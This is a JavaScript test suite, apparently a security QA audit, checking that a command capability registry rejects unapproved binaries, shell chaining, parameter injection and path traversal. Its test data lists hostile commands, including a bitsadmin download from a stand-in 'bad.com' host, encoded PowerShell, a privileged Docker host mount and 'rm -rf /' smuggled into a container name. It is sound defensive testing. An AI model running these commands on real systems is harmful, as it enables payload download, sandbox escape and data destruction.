/**
 * Independent QA Audit — Phase 2: Execution Boundary & Adversarial Injection Test Suite
 * 
 * Tests that NO command or argument can escape capability boundaries, perform
 * shell interpolation, execute unapproved binaries, or subvert argument schemas.
 */

import assert from 'assert';
import path from 'path';
import {
  mapCommandToCapability,
  validateCapabilityInvocation,
  executeCapability,
  validateSafeRelativePath,
  CAPABILITIES,
  ERROR_CODES
} from '../../knowledge/capability_registry.js';
import { isDestructiveOperation } from '../../knowledge/no_delete_safety_policy.js';
import { evaluateToolCommandPolicy, RISK_LEVELS } from '../../knowledge/tool_policy_sandbox.js';

export async function runExecutionBoundaryTests() {
  console.log('\n================================================================');
  console.log('🧪 QA AUDIT PHASE 2: EXECUTION BOUNDARY & ADVERSARIAL INJECTIONS');
  console.log('================================================================\n');

  let passed = 0;
  let total = 0;

  function test(name, fn) {
    total++;
    try {
      fn();
      passed++;
      console.log(`  ✅ [PASS] ${name}`);
    } catch (err) {
      console.error(`  ❌ [FAIL] ${name}`);
      console.error(`     Error: ${err.message}`);
      throw err;
    }
  }

  async function asyncTest(name, fn) {
    total++;
    try {
      await fn();
      passed++;
      console.log(`  ✅ [PASS] ${name}`);
    } catch (err) {
      console.error(`  ❌ [FAIL] ${name}`);
      console.error(`     Error: ${err.message}`);
      throw err;
    }
  }

  // 1. Novel Arbitrary Non-Destructive Binaries Must Be Rejected
  console.log('--- Sub-Suite 2.1: Novel Arbitrary Binaries Rejection ---');
  const novelUnapprovedCommands = [
    'net user',
    'powershell Get-Process',
    'powershell -enc aQBlAHgA',
    'wmic process list',
    'tasklist /svc',
    'systeminfo',
    'sc query',
    'nslookup evil.com',
    'tracert 8.8.8.8',
    'certutil -decode payload.txt out.exe',
    'bitsadmin /transfer job http://bad.com file.exe',
    'reg query HKLM\\Software',
    'rundll32.exe user32.dll,LockWorkStation',
    'python -m http.server 8000',
    'ruby -e "puts 1"',
    'perl -e "print 1"',
    'php -r "phpinfo();"',
    'docker run --privileged -v /:/host alpine',
    'git config --global user.name "Hacker"'
  ];

  novelUnapprovedCommands.forEach((cmd, idx) => {
    test(`2.1.${idx + 1} Reject unapproved binary command: "${cmd.substring(0, 35)}..."`, () => {
      const mapped = mapCommandToCapability(cmd);
      assert.strictEqual(mapped.valid, false, `Command "${cmd}" must be rejected by capability mapper`);
    });
  });

  // 2. Metacharacter & Obfuscated Command Chaining Rejection
  console.log('\n--- Sub-Suite 2.2: Advanced Metacharacter & Chaining Attacks ---');
  const chainingAttacks = [
    'git status%0Awhoami',
    'git status\x00whoami',
    'git status && calc.exe',
    'git status || calc.exe',
    'git status; calc.exe',
    'git status | calc.exe',
    'git status > file.txt',
    'git status < file.txt',
    'git status >> file.txt',
    'git status 2>&1',
    'git status &',
    'git status $(calc.exe)',
    'git status `calc.exe`',
    'git status ${IFS}whoami',
    'git status\r\nwhoami'
  ];

  chainingAttacks.forEach((cmd, idx) => {
    test(`2.2.${idx + 1} Reject chaining/metacharacter vector: "${cmd.replace(/[\x00\r\n]/g, ' ')}"`, () => {
      const mapped = mapCommandToCapability(cmd);
      assert.strictEqual(mapped.valid, false, `Chained command "${cmd}" must be rejected`);
    });
  });

  // 3. Capability Schema Parameter Injection & Traversal
  console.log('\n--- Sub-Suite 2.3: Capability Schema Boundary & Parameter Bounds ---');
  
  test('2.3.1 git:status rejects arbitrary unexpected flags', () => {
    const res = validateCapabilityInvocation(CAPABILITIES.GIT_STATUS, { arbitraryFlag: '--exec=cmd' });
    assert.strictEqual(res.valid, false);
  });

  test('2.3.2 docker:logs rejects injection in container name', () => {
    const res = validateCapabilityInvocation(CAPABILITIES.DOCKER_LOGS, { container: 'web; rm -rf /' });
    assert.strictEqual(res.valid, false);
  });

  test('2.3.3 docker:logs rejects negative lines limit', () => {
    const res = validateCapabilityInvocation(CAPABILITIES.DOCKER_LOGS, { container: 'web_api', lines: -5 });
    assert.strictEqual(res.valid, false);
  });

  test('2.3.4 git:diff rejects arbitrary flag injection target', () => {
    const res = validateCapabilityInvocation(CAPABILITIES.GIT_DIFF, { target: '--no-index / /dev/null' });
    assert.strictEqual(res.valid, false);
  });

  test('2.3.5 git:diff rejects path traversal target', () => {
    const res = validateCapabilityInvocation(CAPABILITIES.GIT_DIFF, { target: '../../../../Windows/System32/drivers/etc/hosts' });
    assert.strictEqual(res.valid, false);
  });

  test('2.3.6 inspect_filesystem rejects path traversal', () => {
    const res = validateCapabilityInvocation(CAPABILITIES.INSPECT_FILESYSTEM, { path: '../../Windows' });
    assert.strictEqual(res.valid, false);
  });

  test('2.3.7 free_port rejects privileged system port (< 1024)', () => {
    const res = validateCapabilityInvocation(CAPABILITIES.FREE_PORT, { port: 80 });
    assert.strictEqual(res.valid, false);
  });

  test('2.3.8 free_port rejects out-of-range port (> 65535)', () => {
    const res = validateCapabilityInvocation(CAPABILITIES.FREE_PORT, { port: 70000 });
    assert.strictEqual(res.valid, false);
  });

  test('2.3.9 run_tests rejects unapproved runner binary', () => {
    const res = validateCapabilityInvocation(CAPABILITIES.RUN_TESTS, { runner: 'malicious_runner.exe' });
    assert.strictEqual(res.valid, false);
  });

  test('2.3.10 inspect_runtime rejects unsupported runtime target', () => {
    const res = validateCapabilityInvocation(CAPABILITIES.INSPECT_RUNTIME, { runtime: 'ruby' });
    assert.strictEqual(res.valid, false);
  });

  // 4. Live Governed Capability Execution Tests
  console.log('\n--- Sub-Suite 2.4: Governed Capability Execution Verifications ---');

  await asyncTest('2.4.1 git:status executes with discrete arguments array', async () => {
    const result = await executeCapability(CAPABILITIES.GIT_STATUS, { short: true });
    assert.strictEqual(result.success, true);
    assert.strictEqual(result.governance, 'CAPABILITY_SCOPED');
    assert.ok(Array.isArray(result.argv));
  });

  await asyncTest('2.4.2 git_worktree_list executes with bounded timeout and verified schema', async () => {
    const result = await executeCapability(CAPABILITIES.GIT_WORKTREE_LIST, {});
    assert.strictEqual(result.success, true);
    assert.strictEqual(result.governance, 'CAPABILITY_SCOPED');
    assert.ok(typeof result.output === 'string');
  });

  await asyncTest('2.4.3 Unregistered capability execution fails closed without spawning', async () => {
    const result = await executeCapability('unregistered_exploit_capability', {});
    assert.strictEqual(result.success, false);
    assert.strictEqual(result.governance, 'FAIL_CLOSED');
  });

  console.log(`\nPhase 2 Complete: ${passed}/${total} assertions passed.`);
  return { passed, total };
}
